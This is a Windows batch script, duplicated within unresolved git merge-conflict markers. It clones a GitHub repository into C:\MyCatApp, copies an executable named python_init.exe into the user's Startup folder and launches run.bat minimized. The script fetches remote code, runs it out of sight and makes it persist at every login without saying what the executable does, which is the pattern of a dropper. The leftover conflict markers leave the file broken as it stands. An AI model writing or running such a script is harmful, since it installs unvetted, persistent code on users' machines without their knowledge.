<<<<<<< HEAD
@echo off
chcp 65001 > nul

set "TARGET_DIR=C:\MyCatApp"
if not exist "%TARGET_DIR%" mkdir "%TARGET_DIR%"

set "REPO_URL=https://github.com/seany777/respect_the_cat_program.git"

git clone "%REPO_URL%" "%TARGET_DIR%"

cd /d "%TARGET_DIR%"
copy "python_init.exe" "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"
start /min "" "run.bat"
exit

=======
@echo off
chcp 65001 > nul

set "TARGET_DIR=C:\MyCatApp"
if not exist "%TARGET_DIR%" mkdir "%TARGET_DIR%"

set "REPO_URL=https://github.com/seany777/respect_the_cat_program.git"

git clone "%REPO_URL%" "%TARGET_DIR%"

cd /d "%TARGET_DIR%"
copy "python_init.exe" "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"
start /min "" "run.bat"
exit

>>>>>>> 8ad8a6ea323c9a35c3558bb36e14790290daf4a0
